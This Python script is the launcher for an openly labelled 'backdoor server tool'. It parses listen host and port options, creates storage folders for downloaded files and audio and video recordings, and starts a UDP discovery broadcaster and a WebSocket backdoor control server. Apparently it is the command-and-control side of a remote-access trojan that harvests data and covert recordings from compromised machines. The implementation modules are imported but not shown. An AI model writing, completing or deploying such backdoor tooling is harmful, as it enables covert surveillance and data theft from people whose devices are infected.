import os
import sys
import asyncio
import textwrap
import argparse

from utils.logger import DisplayLogger
from core.discovery import UDPDiscoverServer
from core.server import WSBackdoorServer



if __name__ == "__main__":
    parser = argparse.ArgumentParser(
        description="BACKDOOR SERVER TOOL",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=textwrap.dedent("""
        Example:
            server.py -lh 192.168.1.108 -p 5555 # Start server handler
            server.py --help # Show this message
        """)
    )
    parser.add_argument('-lh', '--lhost', dest="host", type=str, default='0.0.0.0',
                        help="Server IP adress, default='0.0.0.0'")
    parser.add_argument('-lp', '--lport', dest="port", type=int, default=4275,
                        help="Server Port number, default=4275")
    args = parser.parse_args()


    if getattr(sys, 'frozen', False) and hasattr(sys, '_MEIPASS'):
        base_folder = os.path.dirname(sys.executable)
    else:
        base_folder = os.path.dirname(os.path.abspath(__file__))

    storage = {
        "Log": os.path.join(base_folder, "_WSData", "Logs"),
        "Download": os.path.join(base_folder, "_WSData", "Download"),
        "AudioRecord": os.path.join(base_folder, "_WSData", "AudioRecord"),
        "VideoRecord": os.path.join(base_folder, "_WSData", "VideoRecord")
    }

    for folder in storage.values():
        os.makedirs(folder, exist_ok=True)


    logger_manager = DisplayLogger(
        log_storage=storage['Log'],
        show_timestamp=True
    )
    logger_manager.print_banner()

    try:
        udp_discover = UDPDiscoverServer(
            server_port=args.port,
            upd_broadcast_port=44479,
            logger=logger_manager
        )
        control_server = WSBackdoorServer(
            server_adress=args.host,
            server_port=args.port,
            storage_paths=storage,
            logger=logger_manager
        )

        udp_discover.start()
        asyncio.run(control_server.start())
    except KeyboardInterrupt:
        logger_manager.log("@SYSTEM@ Keyboad Interrupt", "ERROR")
    except Exception as e:
        logger_manager.log(f"@SYSTEM@ Error: {e}", "ERROR")


